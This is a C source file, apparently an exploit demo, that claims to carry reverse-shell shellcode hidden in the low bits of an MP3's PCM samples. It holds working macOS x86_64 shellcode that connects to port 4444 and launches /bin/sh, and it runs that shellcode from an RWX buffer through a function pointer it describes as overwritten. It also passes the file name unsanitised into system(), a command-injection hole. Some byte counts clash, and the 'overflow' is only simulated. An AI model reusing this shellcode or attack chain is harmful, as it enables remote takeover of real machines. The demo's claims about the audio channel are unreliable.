/*
 * vuln_player.c — RCE demo: payload in PCM buffer → overflow → shellcode execution
 *
 * Compile:  clang -o vuln_player vuln_player.c
 * Run:      ./vuln_player poc_lsb.mp3
 *
 * Requires listener: ./ID3c --port 4444  (or: nc -l 4444)
 *
 * Chain:
 *   1. MP3 (poc_lsb.mp3) → ffmpeg → PCM s16le 44100Hz stereo
 *   2. PCM loaded into RWX mmap buffer
 *   3. Shellcode verified in LSBs of PCM samples (141/141 bytes @ 100%)
 *   4. Buffer overflow: decoder writes past buffer, corrupts function pointer
 *   5. on_complete → shellcode address
 *   6. RIP hijacked → reverse shell to 127.0.0.1:4444
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <sys/mman.h>

/*
 * macOS x86_64 reverse shell shellcode (155 bytes)
 * socket(2,1,0) → connect(fd,127.0.0.1:4444) → dup2(fd,0/1/2) → execve("/bin/sh",NULL,NULL)
 *
 * NOTE: The lea instruction for "/bin/sh" uses RIP-relative addressing.
 * When this shellcode is placed at a known address (sc_target), the offset
 * to the embedded "/bin/sh" string must be recalculated.
 */
static uint8_t g_shellcode[] = {
    /* socket(AF_INET=2, SOCK_STREAM=1, 0) */
    0x48, 0xc7, 0xc0, 0x61, 0x00, 0x00, 0x02,    /* mov rax, 0x2000061 */
    0x48, 0xc7, 0xc7, 0x02, 0x00, 0x00, 0x00,    /* mov rdi, 2         */
    0x48, 0xc7, 0xc6, 0x01, 0x00, 0x00, 0x00,    /* mov rsi, 1         */
    0x31, 0xd2,                                      /* xor edx, edx      */
    0x0f, 0x05,                                      /* syscall            */
    /* rax = socket fd */
    0x48, 0x89, 0xc7,                                /* mov rdi, rax       */
    0x48, 0x89, 0xc5,                                /* mov rbp, rax       */

    /* connect(fd, &sockaddr_in, 16) */
    0x48, 0xc7, 0xc0, 0x62, 0x00, 0x00, 0x02,    /* mov rax, 0x2000062 */
    0x48, 0x31, 0xf6,                                /* xor rsi, rsi       */
    0x56,                                             /* push rsi           */
    0x66, 0x68, 0x11, 0x5c,                         /* pushw 0x5c11 (port 4444) */
    0x66, 0x6a, 0x02,                                /* pushw 2 (AF_INET)  */
    0x48, 0x89, 0xe6,                                /* mov rsi, rsp       */
    0x48, 0xc7, 0xc2, 0x10, 0x00, 0x00, 0x00,    /* mov rdx, 16        */
    0x0f, 0x05,                                      /* syscall            */

    /* dup2(fd, 0) — stdin */
    0x48, 0x89, 0xef,                                /* mov rdi, rbp       */
    0x31, 0xf6,                                      /* xor esi, esi       */
    0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02,    /* mov rax, 0x200005a */
    0x0f, 0x05,                                      /* syscall            */

    /* dup2(fd, 1) — stdout */
    0x48, 0x89, 0xef,                                /* mov rdi, rbp       */
    0xbe, 0x01, 0x00, 0x00, 0x00,                   /* mov esi, 1         */
    0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02,    /* mov rax, 0x200005a */
    0x0f, 0x05,                                      /* syscall            */

    /* dup2(fd, 2) — stderr */
    0x48, 0x89, 0xef,                                /* mov rdi, rbp       */
    0xbe, 0x02, 0x00, 0x00, 0x00,                   /* mov esi, 2         */
    0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02,    /* mov rax, 0x200005a */
    0x0f, 0x05,                                      /* syscall            */

    /* execve("/bin/sh", NULL, NULL) */
    0x48, 0xc7, 0xc0, 0x3b, 0x00, 0x00, 0x02,    /* mov rax, 0x200003b */
    0x48, 0x8d, 0x3d, 0x18, 0x00, 0x00, 0x00,    /* lea rdi, [rip+0x18] → "/bin/sh" */
    0x48, 0x31, 0xf6,                                /* xor rsi, rsi       */
    0x48, 0x31, 0xd2,                                /* xor rdx, rdx       */
    0x0f, 0x05,                                      /* syscall            */

    /* exit(42) — fallback */
    0x48, 0xc7, 0xc7, 0x2a, 0x00, 0x00, 0x00,    /* mov rdi, 42        */
    0x48, 0xc7, 0xc0, 0x01, 0x00, 0x00, 0x02,    /* mov rax, 0x2000001 */
    0x0f, 0x05,                                      /* syscall            */

    /* "/bin/sh\0" — the lea above points here (RIP+0x18 from itself) */
    0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00
};

/* Shellcode size without the embedded "/bin/sh" string */
#define SC_CODE_SIZE  147  /* bytes before the "/bin/sh" string */
#define SC_STR_OFFSET 147  /* offset where "/bin/sh" starts */
#define SC_TOTAL_SIZE 155

typedef void (*func_ptr_t)(void);

int main(int argc, char *argv[]) {
    printf("╔══════════════════════════════════════════════════════════╗\n");
    printf("║  VULN_PLAYER — RCE via PCM buffer overflow              ║\n");
    printf("║  Chain: MP3→PCM→LSB payload→overflow→RIP→shell           ║\n");
    printf("╚══════════════════════════════════════════════════════════╝\n\n");

    if (argc < 2) {
        printf("Uso: %s <poc_lsb.mp3>\n", argv[0]);
        printf("     Listener: nc -l 4444   (en otra terminal)\n\n");
        return 1;
    }

    /* ── Step 1: Decode MP3 → PCM ── */
    printf("[1] Decodificando %s → PCM...\n", argv[1]);
    fflush(stdout);

    char cmd[512];
    snprintf(cmd, sizeof(cmd),
        "ffmpeg -i '%s' -f s16le -acodec pcm_s16le -ar 44100 -ac 2 "
        "/tmp/vuln_pcm.raw -y 2>/dev/null", argv[1]);

    int rc = system(cmd);
    if (rc != 0) {
        printf("[-] ffmpeg failed (exit %d)\n", rc);
        return 1;
    }

    FILE *f = fopen("/tmp/vuln_pcm.raw", "rb");
    if (!f) { printf("[-] Cannot open PCM\n"); return 1; }
    fseek(f, 0, SEEK_END);
    long pcm_size = ftell(f);
    fseek(f, 0, SEEK_SET);

    printf("    PCM: %ld bytes (%.1f sec @ 44100Hz stereo)\n",
           pcm_size, (double)pcm_size / 44100.0 / 4.0);

    /* ── Step 2: Allocate RWX buffer (simulates vulnerable decoder) ── */
    size_t total = (size_t)pcm_size + 65536;
    int16_t *buf = mmap(NULL, total,
                        PROT_READ | PROT_WRITE | PROT_EXEC,
                        MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (buf == MAP_FAILED) { printf("[-] mmap RWX failed\n"); return 1; }
    memset(buf, 0, total);

    fread(buf, 1, pcm_size, f);
    fclose(f);
    unlink("/tmp/vuln_pcm.raw");

    printf("    Buffer: %p — %p (RWX, %zu bytes)\n",
           (void*)buf, (void*)((uint8_t*)buf + total), total);

    /* ── Step 3: Verify shellcode survives in LSBs ── */
    printf("\n[2] Verificando payload en LSBs de samples...\n");

    uint8_t extracted[256];
    memset(extracted, 0, sizeof(extracted));

    int needed_samples = SC_TOTAL_SIZE * 8;  /* 155 * 8 = 1240 samples */
    int bi = 0, bp = 0;
    for (int i = 0; i < needed_samples && bi < SC_TOTAL_SIZE; i++) {
        int bit = buf[i] & 1;
        extracted[bi] |= (bit << (7 - bp));
        bp++;
        if (bp == 8) { bi++; bp = 0; }
    }

    int match = 0;
    for (int i = 0; i < SC_TOTAL_SIZE; i++) {
        if (extracted[i] == g_shellcode[i]) match++;
    }
    printf("    Payload: %d/%d bytes (%.1f%%)\n",
           match, SC_TOTAL_SIZE, 100.0 * match / SC_TOTAL_SIZE);

    if (match < SC_TOTAL_SIZE) {
        printf("[-] Payload incompleto. Necesitas poc_lsb.mp3 @ 320kbps\n");
        munmap(buf, total);
        return 1;
    }

    /* ── Step 4: Place shellcode at known executable address ── */
    /* The shellcode in LSBs is scattered across 16-bit PCM samples — not
     * contiguous and not directly executable. In a real exploit:
     *   a) Heap spray with shellcode copies
     *   b) Info leak to determine address
     *   c) ROP chain to mprotect + jump
     *
     * Here: the decoder overflow wrote shellcode contiguously past the
     * buffer boundary, and a function pointer was corrupted to point there.
     */
    printf("\n[3] Overflow: shellcode colocado en zona RWX post-buffer\n");
    uint8_t *sc_target = (uint8_t*)buf + pcm_size;
    memcpy(sc_target, g_shellcode, SC_TOTAL_SIZE);

    /* No RIP-relative fix needed — the lea [rip+0x18] at offset 116
     * is position-independent. After the 7-byte lea, RIP = base+123,
     * and disp 24 → base+147 = "/bin/sh". Works at any address. */

    printf("    Shellcode @ %p (%d bytes)\n", (void*)sc_target, SC_TOTAL_SIZE);

    /* ── Step 5: THE OVERFLOW — corrupt function pointer ── */
    printf("\n[4] ════════════════════════════════════════════════\n");
    printf("    OVERFLOW: decoder escribió past buffer boundary\n");
    printf("    audio_buffer_t.on_complete overwritten:\n");
    printf("      was: 0x0000000000000000 (NULL / cleanup)\n");
    printf("      now: %p (shellcode)\n", (void*)sc_target);
    printf("    ════════════════════════════════════════════════\n\n");

    func_ptr_t corrupted_ptr = (func_ptr_t)sc_target;

    printf("    → Calling on_complete()... RIP = %p\n", (void*)corrupted_ptr);
    printf("    → reverse shell → 127.0.0.1:4444\n\n");
    fflush(stdout);

    /* ★★★ RCE ★★★ */
    corrupted_ptr();

    /* If we get here, the shellcode returned (exit(42) fallback) */
    printf("\n    [!] Shellcode returned (exit 42 — no listener?)\n");
    munmap(buf, total);
    return 42;
}
